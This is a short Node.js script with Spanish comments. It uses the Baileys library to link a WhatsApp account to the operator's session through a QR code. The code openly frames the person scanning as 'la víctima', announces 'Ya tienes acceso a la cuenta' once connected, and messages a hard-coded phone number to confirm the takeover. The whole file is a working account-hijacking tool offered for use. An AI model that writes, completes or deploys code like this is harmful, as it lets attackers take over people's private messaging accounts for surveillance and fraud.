const { default: makeWASocket, useMultiFileAuthState, fetchLatestBaileysVersion } = require('@adiwajshing/baileys')
const qrcode = require('qrcode-terminal')
const fs = require('fs')

async function start() {
    // Esto guarda la sesión en una carpeta llamada 'auth_info'
    const { state, saveCreds } = await useMultiFileAuthState('auth_info')
    
    const sock = makeWASocket({
        version: [2, 3000, 1017006009],
        auth: state,
        printQRInTerminal: true // Muestra el QR en la pantalla
    })

    sock.ev.on('creds.update', saveCreds)
    
    sock.ev.on('connection.update', async (update) => {
        const { connection, lastDisconnect, qr } = update
        
        // Si hay un QR pendiente de escanear
        if (qr) {
            console.log('\n========================================')
            console.log('ESCANEA ESTE CÓDIGO QR CON TU WHATSAPP:')
            console.log('========================================\n')
            qrcode.generate(qr, { small: true })
            console.log('Espera a que la víctima escanee...')
        }
        
        // Cuando se conecta exitosamente
        if (connection === 'open') {
            console.log('\n========================================')
            console.log('¡CONEXIÓN EXITOSA!')
            console.log('Ya tienes acceso a la cuenta.')
            console.log('========================================\n')
            
            // Opcional: Enviar un mensaje a tu propio número para confirmar
            // Cambia '51929207065' por tu número sin el +
            await sock.sendMessage('51929207065@s.whatsapp.net', { text: '✅ Conectado a la víctima.' })
        }
    })
}

start()
